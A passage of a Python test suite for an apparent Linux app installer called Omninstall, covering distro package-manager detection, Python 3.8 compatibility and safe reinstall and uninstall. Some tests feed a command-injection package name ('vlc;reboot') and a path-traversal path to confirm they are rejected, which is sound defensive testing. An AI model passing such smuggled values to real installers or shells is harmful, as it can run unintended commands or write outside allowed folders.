        ui.view.terminate_web_process()
        ui.sleep(1)
        self.assertTrue(ui.wait("document.querySelectorAll('#home-picks .card').length", 40), "empty after the engine died")
        self.assertGreater(ui.colours(TMP / "w.png"), 20)
        self.assertTrue((core.DATA / "window").is_dir())   # its data, inside Omninstall's folder


class TestDistros(unittest.TestCase):
    def fake(self, rel, tools):
        from unittest import mock
        def which(*names):
            return next((f"/usr/bin/{n}" for n in names if n in tools), None)
        def out(argv, timeout=8, **kw):
            cmd = " ".join([os.path.basename(str(argv[0])), *map(str, argv[1:])])
            for k, v in ANSWERS.items():
                if cmd.startswith(k):
                    return v
            return ""
        return [mock.patch.object(system, "os_release", lambda: rel), mock.patch.object(system, "which", which),
                mock.patch.object(system, "out", out), mock.patch.object(system.os.path, "exists", lambda p: False)]

    def run_in(self, distro, fn):
        rel, tools, want = DISTROS[distro]
        patches = self.fake(rel, tools)
        for p in patches:
            p.start()
        try:
            return fn(system.PM.detect(), want)
        finally:
            for p in patches:
                p.stop()

    def test_elige_el_gestor(self):
        for d in DISTROS:
            with self.subTest(d):
                self.run_in(d, lambda pm, want: self.assertEqual(pm.name, want))

    def test_busca_y_entiende(self):
        for d in DISTROS:
            if DISTROS[d][2] in ("emerge", "nix"):
                continue
            with self.subTest(d):
                rows = self.run_in(d, lambda pm, _w: pm.search("vlc"))
                self.assertEqual(rows[0][0], "vlc", rows)
                self.assertTrue(all(not r[0].endswith(("-dev", "-devel")) for r in rows))

    def test_dueno_y_version(self):
        for d, path, owner, ver in (("Arch", "/usr/bin/ls", "coreutils", "5.2.037-1"), ("Alpine", "/bin/busybox", "busybox", "5.2.37-r0"),
                                    ("Void", "/usr/bin/ls", "coreutils", "5.2.37_1"), ("Fedora", "/usr/bin/ls", "coreutils", "5.2.37-1.fc43"),
                                    ("Debian", "/usr/bin/ls", "coreutils", "5.2.21-2ubuntu4")):
            with self.subTest(d):
                self.run_in(d, lambda pm, _w: (self.assertEqual(pm.owner(path), owner), self.assertEqual(pm.version("bash"), ver)))

    def test_ordenes_de_instalar(self):
        for d in DISTROS:
            with self.subTest(d):
                def check(pm, _w):
                    st = pm.install(["vlc"])
                    cmds = st.root or [st.argv]
                    self.assertEqual(cmds[-1][-1] if pm.name != "nix" else cmds[-1][-1], "vlc" if pm.name != "nix" else "nixpkgs#vlc")
                    with self.assertRaises(core.OmninstallError):
                        pm.install(["vlc;reboot"])
                    try:
                        st = pm.install_file("/tmp/x.pkg", "0" * 64)
                        self.assertIn("/tmp/x.pkg", st.preview())
                        self.assertNotIn("sha256sum", st.preview())
                        self.assertIn("0" * 64, st.root[-1])         # root never installs it without its fingerprint
                    except core.OmninstallError:
                        pass   # managers without loose packages say so clearly
                    pm.remove("vlc")
                self.run_in(d, check)

    def test_desconocido_avisa(self):
        pm = system.PM("none")
        for call in (lambda: pm.install(["vlc"]), lambda: pm.remove("vlc"), lambda: pm.install_file("/tmp/a.deb")):
            with self.assertRaises(core.OmninstallError):
                call()

# --------------------------------------------------------------------------- old Pythons (Ubuntu 20.04 has 3.8)
NEWER = {  # what does not exist in Python 3.8, and the version that brought it
    r"\.removeprefix\(|\.removesuffix\(": "3.9", r"\bfunctools\.cache\b|^from functools import .*\bcache\b": "3.9",
    r"\bzip\([^)]*strict=": "3.10", r"^\s*match .+:\s*$": "3.10", r"\btomllib\b": "3.11", r"datetime\.UTC\b": "3.11",
    r"\.is_relative_to\(": "3.9", r"\bmath\.lcm\b": "3.9", r"\.bit_count\(": "3.10", r"\bExceptionGroup\b|except\*": "3.11",
    r"\bfilter=[\"']data[\"']": "3.12", r"^\s*type \w+ =": "3.12", r"\bimport compression\b(?!.*except)": "3.14",
}


def fstring_reuse(path):
    """f-strings that reuse their own quote inside {…}: only valid since Python 3.12 (PEP 701)."""
    import tokenize
    if not hasattr(tokenize, "FSTRING_START"):
        return []
    bad, stack = [], []
    with open(path, "rb") as f:
        for tok in tokenize.tokenize(f.readline):
            if tok.type in (tokenize.STRING, tokenize.FSTRING_START):
                body = tok.string.lstrip("rRbBuUfF")
                q = body[:3] if body[:3] in ('"""', "\'\'\'") else body[:1]
                if any(len(o) == 1 and o == q[0] for o in stack):
                    bad.append(tok.start[0])
                if tok.type == tokenize.FSTRING_START:
                    stack.append(q)
            elif tok.type == tokenize.FSTRING_END and stack:
                stack.pop()
    return bad


class TestCompat(unittest.TestCase):
    FILES = sorted((ROOT / "backend").glob("*.py")) + [ROOT / "bin/omninstall", Path(__file__)]

    def test_sintaxis_38(self):
        import ast
        for f in self.FILES:
            with self.subTest(f.name):
                ast.parse(f.read_text("utf-8"), str(f), feature_version=(3, 8))
                self.assertEqual(fstring_reuse(f), [], f"{f.name}: f-string reusing its quote (Python 3.12+)")

    def test_funciones_modernas(self):
        import re
        for f in self.FILES:
            if f.name in ("engine.py", "cleaner.py"):
                continue
            text = f.read_text("utf-8")
            for pat, ver in NEWER.items():
                if f.name == "test_omninstall.py" and pat.startswith(r"\.remove"):
                    continue
                for m in re.finditer(pat, text, re.M):
                    line = text[:m.start()].count("\n") + 1
                    ctx = text[max(0, m.start() - 200):m.start()]
                    if "try:" in ctx[-120:] or "hasattr" in ctx or "version_info" in ctx:
                        continue   # guarded
                    self.fail(f"{f.name}:{line} needs Python {ver}: {m.group(0)!r}")


# --------------------------------------------------------------------------- the box: Windows programs, build scripts, 7-Zip
class TestNombres(unittest.TestCase):
    def test_nada_sin_importar(self):
        """A name that nobody defines only fails the day somebody goes through that line."""
        for f in [*sorted((ROOT / "backend").glob("*.py")), ROOT / "bin/omninstall", *sorted((ROOT / "tests").glob("*.py"))]:
            top = symtable.symtable(f.read_text("utf-8"), str(f), "exec")
            known, lost, todo = {*dir(builtins), "__file__", *(x.get_name() for x in top.get_symbols() if x.is_assigned() or x.is_imported() or x.is_namespace())}, set(), [top]
            while todo:
                scope = todo.pop()
                todo += scope.get_children()
                known |= {x.get_name() for x in scope.get_symbols() if x.is_declared_global()}
                lost |= {(x.get_name(), scope.get_name()) for x in scope.get_symbols() if x.is_referenced() and x.is_global()}
            self.assertEqual({x for x in lost if x[0] not in known}, set(), f.name)


class TestReinstalar(unittest.TestCase):
    """Installing again, updating or cancelling never costs you the version (or the data) you had."""
    def setUp(self):
        self.d, self.saved = Path(tempfile.mkdtemp(dir=TMP)), core.Registry.all()
        set_registry({})
        for x in (core.MENU, core.BIN, core.ICONS):
            shutil.rmtree(x, ignore_errors=True)

    def tearDown(self):
        set_registry(self.saved)
        for x in (self.d, core.APPS / "hola", core.APPS / "ffmpeg", core.WINDOWS / "notas", core.MENU, core.BIN, core.ICONS):
            shutil.rmtree(x, ignore_errors=True)

    def pack(self, files):
        """hola.tar.gz: one folder with these files (name: text, or None for a program that is not there)."""
        p = self.d / "hola.tar.gz"
        with tarfile.open(p, "w:gz") as t:
            for n, text in files.items():
                ti = tarfile.TarInfo("hola/" + n)
                ti.mode, ti.size = 0o755, len(text)
                t.addfile(ti, io.BytesIO(text.encode()))
        return inspector.inspect(str(p))

    def job(self, steps):
        j = core.Job(core.T("x", "x"), steps)
        j.execute()
        return j

    def seen(self):
        """All that the app is: its files, menu entry, icon, command and place in the list."""
        files = {str(p): os.readlink(p) if p.is_symlink() else p.read_bytes() for r in (core.APPS, core.MENU, core.BIN, core.ICONS) if r.is_dir() for p in r.rglob("*") if p.is_symlink() or p.is_file() and p.name != "mimeinfo.cache"}
        return files, core.Registry.all()

    ICON = '<svg xmlns="http://www.w3.org/2000/svg" width="48" height="48"/>'
    ENTRY = "[Desktop Entry]\nType=Application\nName=Hola\nExec=hola\nIcon=hola\nTerminal=true\n"

    def test_lo_que_falla_o_se_cancela_deja_la_version_anterior(self):
        one = self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n", "hola.svg": self.ICON, "hola.desktop": self.ENTRY})))
        self.assertEqual(one.state, "done", one.error)
        had = self.seen()
        self.assertEqual(len(had[1]["hola"]["paths"]), 4, had[1])   # folder, menu, icon, command
        bad = self.pack({"LEEME.txt": "nada"})
        self.assertEqual(self.job(linux.portable_steps(bad)).state, "failed")
        self.assertEqual(self.seen(), had)
        # the new one is in already, and then a later step fails or the user cancels
        new = self.pack({"hola": "#!/bin/sh\necho 2\n", "hola.desktop": self.ENTRY.replace("Name=Hola", "Name=Otra")})

        def fail(ctx):
            self.assertIn(b"echo 2", (core.APPS / "hola/hola").read_bytes())
            raise core.OmninstallError("falla", "fails")

        def cancel(ctx):
            ctx.cancel()
            ctx.check()
        for last, state in ((fail, "failed"), (cancel, "cancelled")):
            self.assertEqual(self.job([*linux.portable_steps(new), core.Step(core.T("x", "x"), fn=last)]).state, state)
            self.assertEqual(self.seen(), had)
        with unittest.mock.patch.object(core.shutil, "copyfile", side_effect=OSError(28, "No space left on device")):
            self.assertEqual(self.job(linux.elf_steps({**new, "file": "hola"})).state, "failed")
        self.assertEqual(self.seen(), had)

    def test_reinstalar_no_deja_restos_del_anterior(self):
        self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n", "hola.svg": self.ICON, "hola.desktop": self.ENTRY})))
        j = self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 2\n", "hola.desktop": self.ENTRY})))
        e = core.Registry.all()["hola"]
        self.assertEqual(j.state, "done", j.error)
        self.assertIn(str(core.BIN / "hola"), e["paths"])                  # its command is still its own: it goes with the app
        self.assertEqual(subprocess.run([core.BIN / "hola"], capture_output=True).stdout, b"2\n")
        self.assertEqual(list(core.ICONS.iterdir()), [])                   # the new one has no icon
        self.assertFalse((core.APPS / "hola.old").exists() or (core.APPS / "hola.new").exists())
        self.job(linux.uninstall(e))
        self.assertEqual(self.seen(), ({}, {}))

    def trashed(self, name):
        """What of an app went to the Trash, by its place in it."""
        d = self.d / ".local/share/Trash/files" / name
        return {str(p.relative_to(d)): p.read_text() for p in d.rglob("*") if p.is_file() and not p.is_symlink()}

    def test_lo_que_guardo_dentro_de_su_carpeta_no_se_pierde(self):
        """P53: a game of a .tar.gz saves next to itself. To bring it up to date or to remove it deleted the games."""
        d, one = core.APPS / "hola", {"hola": "#!/bin/sh\necho 1\n", "datos/mapa.txt": "1", "viejo.txt": "1"}
        self.assertEqual(self.job(linux.portable_steps(self.pack(one))).state, "done")
        time.sleep(.03)
        (d / "partidas").mkdir()
        (d / "partidas/uno.sav").write_text("mi partida")
        os.utime(d / "partidas/uno.sav", (1, 1))                           # brought from another PC: it keeps its old date
        (d / "datos/mapa.txt").write_text("cambiado")
        (d / "datos/mio.txt").write_text("mio")
        (d / "nube").symlink_to(self.d)
        (d / "__pycache__").mkdir()
        (d / "__pycache__/x.pyc").write_text("x")
        for n in (2, 3):                                                   # what came through one update comes through the next
            j = self.job(linux.portable_steps(self.pack({"hola": f"#!/bin/sh\necho {n}\n", "datos/mapa.txt": str(n)})))
            self.assertEqual((j.state, (d / "datos/mapa.txt").read_text()), ("done", str(n)), j.error)
            self.assertEqual(sorted(str(p.relative_to(d)) for p in d.rglob("*") if not p.is_dir() or p.is_symlink()), [".omninstall-run", "datos/mapa.txt", "datos/mio.txt", "hola", "nube", "partidas/uno.sav"])
        with unittest.mock.patch.object(uninstaller, "HOME", self.d), unittest.mock.patch.object(uninstaller, "inside_home", lambda p: True):
            j = self.job(linux.uninstall(core.Registry.all()["hola"]))
        self.assertEqual((j.state, self.trashed("hola")), ("done", {"partidas/uno.sav": "mi partida", "datos/mio.txt": "mio"}), j.error)
        self.assertIn("Papelera", j.result["message"]["es"])
        self.assertEqual((list(core.APPS.glob("hola*")), core.Registry.all()), ([], {}))

    def test_si_no_guardo_nada_no_va_nada_a_la_papelera(self):
        self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n"})))
        with unittest.mock.patch.object(uninstaller, "trash", lambda *a, **k: self.fail("nothing was saved in it")):
            j = self.job(linux.uninstall(core.Registry.all()["hola"]))
        self.assertEqual((j.state, "Papelera" in j.result["message"]["es"]), ("done", False), j.error)

    def test_si_lo_guardado_no_cabe_no_se_borra_la_app(self):
        self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n"})))
        time.sleep(.03)
        (core.APPS / "hola/uno.sav").write_text("mi partida")

        def full(*a, **k):
            raise OSError(28, "No space left on device")
        with unittest.mock.patch.object(uninstaller, "trash", full):
            j = self.job(linux.uninstall(core.Registry.all()["hola"]))
        self.assertEqual((j.state, "No space left" in str(j.error)), ("failed", True), j.error)
        self.assertTrue((core.APPS / "hola/hola").exists() and "hola" in core.Registry.all())
        self.assertEqual([(str(p.relative_to(core.APPS)), p.read_text()) for p in core.APPS.glob("hola*/**/uno.sav")], [("hola/uno.sav", "mi partida")])
        self.assertEqual([p.name for p in core.APPS.glob("hola*")], ["hola"])

    def test_la_nueva_trae_un_archivo_donde_tenias_una_carpeta(self):
        self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n"})))
        time.sleep(.03)
        (core.APPS / "hola/datos").mkdir()
        (core.APPS / "hola/datos/uno.sav").write_text("mi partida")
        with unittest.mock.patch.object(uninstaller, "HOME", self.d), unittest.mock.patch.object(uninstaller, "inside_home", lambda p: True):
            j = self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 2\n", "datos": "x"})))
        self.assertEqual((j.state, self.trashed("hola.old").get("datos/uno.sav")), ("done", "mi partida"), j.error)

    def test_las_partidas_de_un_juego_de_windows(self):
        """P53: many old games save in Program Files, next to the program."""
        windows, c = self.wine()
        make_pe(self.d / "pe.exe")
        exe, app = (self.d / "pe.exe").read_bytes(), c / "omninstall"
        self.assertEqual(self.job(windows.exe_steps(self.windows_app("winzip", make_zip(self.d / "uno.zip", {"notas-1.exe": exe, "base.txt": "1"})))).state, "done")
        time.sleep(.03)
        (app / "uno.sav").write_text("mi partida")
        (c / "Program Files/Juego").mkdir(parents=True)
        (c / "Program Files/Juego/dos.sav").write_text("otra")
        (c / "Program Files/Juego/juego.exe").write_text("programa")
        (c / "windows").mkdir()
        (c / "windows/win.log").write_text("x")
        j = self.job(windows.exe_steps(self.windows_app("winzip", make_zip(self.d / "dos.zip", {"notas-2.exe": exe, "base.txt": "2"}))))
        self.assertEqual(j.state, "done", j.error)
        with unittest.mock.patch.object(uninstaller, "HOME", self.d), unittest.mock.patch.object(uninstaller, "inside_home", lambda p: True):
            j = self.job(windows.uninstall(core.Registry.all()["win.notas"]))
        self.assertEqual((j.state, self.trashed("Notas")), ("done", {"omninstall/uno.sav": "mi partida", "Program Files/Juego/dos.sav": "otra"}), j.error)
        self.assertFalse((core.WINDOWS / "notas").exists())

    def test_lo_apuntado_sin_hora(self):
        """The list of a version before did not say the time: the day after is what counts."""
        day = {"date": time.strftime("%Y-%m-%d", time.localtime(time.time() - 3 * 86400))}
        self.assertTrue(time.time() - 3 * 86400 < core.installed_at(day) < time.time() - 86400)
        self.assertEqual([core.installed_at(e) for e in ({"at": 5.5}, {}, {"date": "ayer"}, {"date": None})], [5.5, 0, 0, 0])

    def test_un_apagon_a_medias_no_pierde_la_buena(self):
        self.job(linux.portable_steps(self.pack({"hola": "#!/bin/sh\necho 1\n"})))
        had = self.seen()
        (core.APPS / "hola").rename(core.APPS / "hola.old")                # the power went while the new one was coming in
        self.assertEqual(self.job(linux.portable_steps(self.pack({"LEEME": "nada"}))).state, "failed")
        self.assertEqual(self.seen(), had)

    def test_un_programa_suelto_siempre_queda_en_mis_apps(self):
        f = self.d / "ffmpeg"                                              # a name that is a helper inside other apps
        f.write_bytes(Path("/bin/true").resolve().read_bytes())
        j = self.job(linux.elf_steps(inspector.inspect(str(f))))
        self.assertEqual((j.state, list(core.Registry.all())), ("done", ["ffmpeg"]), j.error)

    def test_letra_a_medias_no_se_queda(self):
        z = self.d / "Letra.zip"
        make_zip(z, {"a.ttf": "x" * 5000, "b.ttf": "y" * 5000}, stored=True)
        z.write_bytes(z.read_bytes().replace(b"y" * 5000, b"z" * 5000))   # damaged: its CRC does not match
        with unittest.mock.patch.object(linux, "FONTS", self.d / "fonts"):
            j = self.job(linux.font_steps({"name": "Letra", "file": "Letra.zip", "path": str(z), "kind": "font"}))
            self.assertEqual(j.state, "failed")
            self.assertEqual([p for p in (self.d / "fonts").rglob("*")], [])

    def test_restos_de_flatpak_solo_si_flatpak_contesta(self):
        for app in ("org.uno.Uno", "org.dos.Dos"):
            (self.d / ".var/app" / app).mkdir(parents=True)
        fake = self.d / "bin"
        fake.mkdir()
        with unittest.mock.patch.object(upkeep, "HOME", self.d), unittest.mock.patch.dict(os.environ, {"PATH": f"{fake}:{os.environ['PATH']}"}):
            for script, left in (("echo org.uno.Uno", ["org.dos.Dos"]), ("exit 1", []), ("echo org.uno.Uno; exit 1", []), ("true", ["org.dos.Dos", "org.uno.Uno"])):
                (fake / "flatpak").write_text(f"#!/bin/sh\n[ \"$1\" = --version ] && echo 1.14 && exit\n{script}\n")
                (fake / "flatpak").chmod(0o755)
                self.assertEqual([x["name"] for x in upkeep.leftovers()], left, script)

    def test_app_de_android_que_ya_estaba_no_se_borra(self):
        fake, log = self.d / "flatpak", self.d / "log"
        fake.write_text(f"#!/bin/sh\necho \"$*\" >> {log}\ncase \"$*\" in *--list) cat {self.d}/list;; *--install*) exit 5;; esac\n")
        fake.chmod(0o755)
        apk = self.d / "a.apk"
        apk.write_bytes(b"PK")
        card = {"name": "Calc", "version": "2", "path": str(apk), "file": "a.apk", "extra": {"package": "org.ejemplo.calc"}}
        with unittest.mock.patch.object(android, "starter_installed", lambda: True), unittest.mock.patch.dict(os.environ, {"PATH": f"{self.d}:{os.environ['PATH']}"}):
            for before, purged in (("org.ejemplo.calc\n", False), ("", True)):
                (self.d / "list").write_text(before)
                log.write_text("")
                self.assertEqual(self.job([s for s in android.starter_steps(card) if s.fn][-3:]).state, "failed")
                self.assertEqual("--purge" in log.read_text(), purged, before)

    def windows_app(self, kind, path, **extra):
        return {"name": "Notas", "version": "1", "kind": kind, "file": Path(path).name, "path": str(path), "bytes": 1, "extra": extra}

    def wine(self, *pieces):
        """Omninstall with a Wine that does nothing: what is under test is what happens to the files."""
        import windows
        c = core.WINDOWS / "notas/drive_c"
        (c / "Program Files").mkdir(parents=True, exist_ok=True)
        (c.parent / "system.reg").write_text("")
        for name, new in (("wine_bin", lambda *a: "/usr/bin/wine"), ("get_engine", lambda ctx: None), ("opener", lambda: "/bin/true"), ("runnable", lambda ctx, p, near=None: p), *pieces):
            p = unittest.mock.patch.object(windows, name, new)
            p.start()
            self.addCleanup(p.stop)
        return windows, c

    def test_msix_danado_no_borra_el_bueno(self):
        windows, c = self.wine()
        make_pe(self.d / "pe.exe")
        exe = (self.d / "pe.exe").read_bytes()
        good = make_zip(self.d / "notas.msix", {"AppxManifest.xml": MANIFEST, "Notas/notas.exe": exe, "Notas/con%20espacio.txt": "1"})
        x = {"exe": "Notas\\notas.exe"}
        j = self.job(windows.msix_steps(self.windows_app("msix", good, **x)))
        self.assertEqual(j.state, "done", j.error)
        app = c / "Program Files/Notas"
        self.assertEqual(core.Registry.all()["win.notas"]["programs"][0]["launch"][4], str(app / "Notas/notas.exe"))
        self.assertTrue((app / "Notas/con espacio.txt").exists())
        bad = make_zip(self.d / "mala.msix", {"AppxManifest.xml": MANIFEST, "Notas/otro.exe": exe})
        self.assertEqual(self.job(windows.msix_steps(self.windows_app("msix", bad, **x))).state, "failed")
        self.assertEqual(sorted(p.name for p in (c / "Program Files").iterdir()), ["Notas"])
        self.assertTrue((app / "Notas/notas.exe").is_file())

    def test_portatil_de_windows_conserva_tus_ajustes(self):
        windows, c = self.wine()
        make_pe(self.d / "pe.exe")
        exe, app = (self.d / "pe.exe").read_bytes(), c / "omninstall"
        one = make_zip(self.d / "uno.zip", {"notas-1.exe": exe, "datos/base.txt": "1"})
        self.assertEqual(self.job(windows.exe_steps(self.windows_app("winzip", one))).state, "done")
        (app / "ajustes.ini").write_text("mis ajustes")
        out_ = self.d / "fuera"
        out_.mkdir()
        (app / "plugins").symlink_to(out_)                                 # made by the program, to get out of its Windows
        broken = make_zip(self.d / "rota.zip", {"notas-2.exe": exe, "datos/base.txt": "2" * 3000}, stored=True)
        broken.write_bytes(broken.read_bytes().replace(b"2" * 3000, b"3" * 3000))
        self.assertEqual(self.job(windows.exe_steps(self.windows_app("winzip", broken))).state, "failed")
        self.assertEqual((app / "datos/base.txt").read_text(), "1")
        two = make_zip(self.d / "dos.zip", {"notas-2.exe": exe, "datos/base.txt": "2", "plugins/x.dll": "x"})
        j = self.job(windows.exe_steps(self.windows_app("winzip", two)))
        self.assertEqual(j.state, "done", j.error)
        self.assertEqual(((app / "ajustes.ini").read_text(), (app / "datos/base.txt").read_text()), ("mis ajustes", "2"))
        self.assertEqual((list(out_.iterdir()), (app / "plugins/x.dll").read_text()), ([], "x"))
        self.assertEqual(core.Registry.all()["win.notas"]["programs"][0]["launch"][4], str(app / "notas-2.exe"))   # the new one, not the old
        self.assertFalse((c / "omninstall.new").exists())
        shutil.rmtree(app)
        app.symlink_to(out_)                                               # its whole folder, a way out
        self.assertEqual(self.job(windows.exe_steps(self.windows_app("winzip", two))).state, "failed")
        self.assertEqual(list(out_.iterdir()), [])

    def exe(self, path, mark=b"", size=0, **kw):
        path.parent.mkdir(parents=True, exist_ok=True)
        make_pe(path, **kw)
        path.write_bytes(path.read_bytes() + mark + b"\0" * size)
        return path

    def test_un_instalador_con_cualquier_nombre_se_instala(self):
        """P47: what is inside a .zip or a disc is installed if it is an installer, whatever its name, and with all that comes with it."""
        ran = []

        def setup(ctx, argv, env, prefix, silent, near=()):
            at = next(i for i, a in enumerate(argv) if i and Path(a).is_file())
            ran.append(([str(a) for a in argv[1:at]] or Path(argv[at]).name, sorted(p.name for p in Path(argv[at]).parent.iterdir()), [str(a) for a in argv[at + 1:]]))
            self.exe(c / "Program Files/Notas/notas.exe")
            return 0
        windows, c = self.wine(("run_setup", setup), ("components_install", lambda *a: None))
        inno = self.exe(self.d / "a.exe", b"Inno Setup").read_bytes()
        plain = self.exe(self.d / "b.exe").read_bytes()
        launched = lambda: core.Registry.all()["win.notas"]["programs"][0]["launch"][4]   # noqa: E731
        for files, first in (({"notas-x64.exe": inno, "datos.bin": "1"}, "notas-x64.exe"), ({"Notas_Setup.exe": inno, "Leeme.txt": "1"}, "Notas_Setup.exe"), ({"notas.msi": "x"}, ["msiexec", "/i"])):
            ran.clear()
            j = self.job(windows.exe_steps(self.windows_app("winzip", make_zip(self.d / "uno.zip", files))))
            self.assertEqual((j.state, ran), ("done", [(first, sorted(files), windows.SILENT["msi" if "msiexec" in first else "inno"])]), j.error)   # by itself, without asking
            self.assertEqual(launched(), str(c / "Program Files/Notas/notas.exe"))
            self.assertFalse(core.Registry.all()["win.notas"].get("portable"))
            shutil.rmtree(c / "Program Files/Notas")
        # a program with a setup.exe that only sets its options: the program is what opens
        j = self.job(windows.exe_steps(self.windows_app("winzip", make_zip(self.d / "dos.zip", {"notas.exe": plain, "setup.exe": plain}))))
        self.assertEqual((j.state, launched()), ("done", str(c / "omninstall/notas.exe")))
        # a disc whose installer is called autorun.exe; the one of Office asks for its key, so it is seen
        for files, first, quiet in (({"autorun.exe": inno, "data/a.cab": "1"}, "autorun.exe", windows.SILENT["inno"]), ({"cosa/x.exe": inno, "autorun.inf": "[autorun]\nopen=cosa\\x.exe"}, "x.exe", windows.SILENT["inno"]),
                                    ({"setup.exe": inno, "proplus.ww/a.cab": "1"}, "setup.exe", [])):
            ran.clear()
            with unittest.mock.patch.object(windows.F, "extract_7z", lambda ctx, p, to, files=files: (to.mkdir(parents=True), [((to / n).parent.mkdir(exist_ok=True), (to / n).write_bytes(d if isinstance(d, bytes) else d.encode())) for n, d in files.items()])):
                j = self.job(windows.iso_steps(self.windows_app("iso", self.d / "disco.iso")))
            self.assertEqual((j.state, ran[0][0], ran[0][2]), ("done", first, quiet), j.error)

    def test_disco_con_el_programa_listo_se_ejecuta(self):
        """P48: no installer: the program that is there is kept and opened, the chosen one if there are several."""
        windows, c = self.wine(("run_setup", lambda *a, **k: self.fail("there is nothing to install")))

        def unpack(ctx, p, to):
            self.exe(to / "App/notas.exe", size=4000)
            self.exe(to / "App/visor.exe")
            (to / "App/datos.pak").write_text("1")
        card = self.windows_app("iso", self.d / "disco.iso", programs=["App/notas.exe", "App/visor.exe"], setup=None)
        with unittest.mock.patch.object(windows.F, "extract_7z", unpack):
            for main, first in ((None, "notas.exe"), ("App/visor.exe", "visor.exe")):
                j = self.job(windows.iso_steps(card, main=main))
                self.assertEqual(j.state, "done", j.error)
                e = core.Registry.all()["win.notas"]
                self.assertEqual((e["programs"][0]["launch"][4], e["portable"]), (str(c / "omninstall/App" / first), True))
            self.assertEqual(self.job(windows.iso_steps(card, main="../../../fuera.exe")).state, "failed")
        self.assertTrue((c / "omninstall/App/datos.pak").exists())
        self.assertFalse(list(core.WORK.glob("iso-*")))

    def test_programa_de_consola_y_script_que_no_instala(self):
        windows, c = self.wine(("run_setup", lambda *a, **k: 0))
        only = make_zip(self.d / "uno.zip", {"notas.exe": self.exe(self.d / "c.exe", gui=False).read_bytes()})
        j = self.job(windows.exe_steps(self.windows_app("winzip", only)))
        self.assertEqual((j.state, core.Registry.all()["win.notas"]["terminal"]), ("done", True), j.error)
        self.assertIn("Terminal=true", next(core.MENU.glob("*win.notas*")).read_text())
        set_registry({})
        bat = self.d / "limpia.bat"
        bat.write_text("@echo off")
        j = self.job(windows.exe_steps(self.windows_app("winscript", bat)))
        self.assertEqual((j.state, core.Registry.all()), ("done", {}), j.error)
        self.assertIn("No ha instalado", j.result["message"]["es"])

    def test_lo_que_se_abrio_y_era_un_instalador_se_adopta(self):
        found = []
        windows, c = self.wine(("programs", lambda prefix: found))
        exe = self.exe(self.d / "notas.exe")
        self.assertEqual(self.job(windows.exe_steps(self.windows_app("exe", exe))).state, "done")
        set_registry({"win.notas": {**core.Registry.all()["win.notas"], "description": core.T("Notas", "Notes")}})
        windows.adopt()
        self.assertTrue(core.Registry.all()["win.notas"]["portable"])       # nothing new: it stays as it was
        inside = self.exe(c / "Program Files/Notas/real.exe")
        found[:] = [("Notas", "", str(inside), "--x")]
        with unittest.mock.patch.object(windows.jail, "alive", lambda p: True):
            windows.adopt()                                                 # still installing: not yet
        self.assertTrue(core.Registry.all()["win.notas"].get("portable"))
        windows.adopt()
        e = core.Registry.all()["win.notas"]
        self.assertEqual((e["programs"][0]["launch"][4:6], e.get("portable"), e["description"]["es"]), ([str(inside), "--x"], None, "Notas"))

    def test_se_abre_solo_al_acabar(self):
        """P48: «Run» opens it; «Install», a terminal program or a PC without a screen, no."""
        windows, _c = self.wine()
        exe, opened = self.exe(self.d / "notas.exe"), []
        card = {**inspector.inspect(str(exe)), "name": "Notas"}
        sid = server.subject("file", card=card, path=str(exe))
        with unittest.mock.patch.object(core, "launch", lambda *a: opened.append(a[0])), unittest.mock.patch.object(windows, "why_no_wine", lambda: None), \
                unittest.mock.patch.dict(os.environ, {"DISPLAY": ":9"}):
            run = lambda: server.install_job(server.SUBJECTS[sid], "wine", {"subject": sid})   # noqa: E731
            j = run()
            j.execute()
            self.assertEqual((j.state, len(opened)), ("done", 1), j.error)
            self.assertIn("se está abriendo", j.result["message"]["es"])
            self.assertEqual(opened[0][4], str(core.WINDOWS / "notas/drive_c/omninstall/notas.exe"))
            with unittest.mock.patch.dict(os.environ):
                os.environ.pop("DISPLAY")
                os.environ.pop("WAYLAND_DISPLAY", None)
                run().execute()
            make_pe(exe, gui=False)
            run().execute()
            self.assertEqual(len(opened), 1)

    def test_instalador_que_falla_al_actualizar_lo_dice(self):
        calls, end = [], [67]                                              # 1603, the eight bits that Linux keeps

        def setup(ctx, argv, env, prefix, silent, near=()):
            calls.append(silent)
            if end[0] in (0, 194):
                (exe.parent / "nuevo.exe").write_bytes(b"MZ")
            return end[0]
        windows, c = self.wine(("run_setup", setup), ("programs", lambda prefix: [("Notas", "C:\\notas.exe", str(exe), "")]))
        exe = c / "Program Files/Notas/notas.exe"
        exe.parent.mkdir(parents=True)
        make_pe(exe)
        set_registry({"win.notas": {"id": "win.notas", "name": "Notas", "kind": "windows", "prefix": str(c.parent), "paths": []}})
        card = self.windows_app("msi", self.d / "notas.msi")
        j = self.job(windows.exe_steps(card))
        self.assertEqual((j.state, calls), ("failed", [True, False]))      # in silence, and then with its window
        self.assertIn("67", j.error["es"])
        end[0] = 194                                                       # 3010: installed, it asks to restart
        self.assertEqual(self.job(windows.exe_steps(card)).state, "done")

    def test_reinstalar_un_programa_sin_accesos_directos(self):
        """The same program again leaves nothing new, and it was taken for an installer that had done nothing."""
        def setup(ctx, argv, env, prefix, silent, near=()):
            exe.write_bytes(exe.read_bytes() + b"\0")
            return 0
        windows, c = self.wine(("run_setup", setup), ("programs", lambda prefix: []))
        exe = c / "Program Files/Notas/notas.exe"
        exe.parent.mkdir(parents=True)
        make_pe(exe)
        set_registry({"win.notas": {"id": "win.notas", "name": "Notas", "kind": "windows", "prefix": str(c.parent), "paths": []}})
        j = self.job(windows.exe_steps(self.windows_app("msi", self.d / "notas.msi")))
        self.assertEqual(j.state, "done", j.error)
        self.assertEqual(core.Registry.all()["win.notas"]["programs"][0]["launch"][4], str(exe))

    def test_cancelar_justo_al_arrancar_una_orden(self):
        job, popen = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), ["sleep", "30"])]), subprocess.Popen

        def slow(*a, **k):
            p = popen(*a, **k)
            job.cancel()                                                   # it is running, and the job does not know it yet
            return p
        t0 = time.time()
        with unittest.mock.patch.object(core.subprocess, "Popen", slow):
            job.execute()
        self.assertEqual(job.state, "cancelled")
        self.assertLess(time.time() - t0, 10)

    def test_ctrl_c_deshace_lo_que_estaba_a_medias(self):
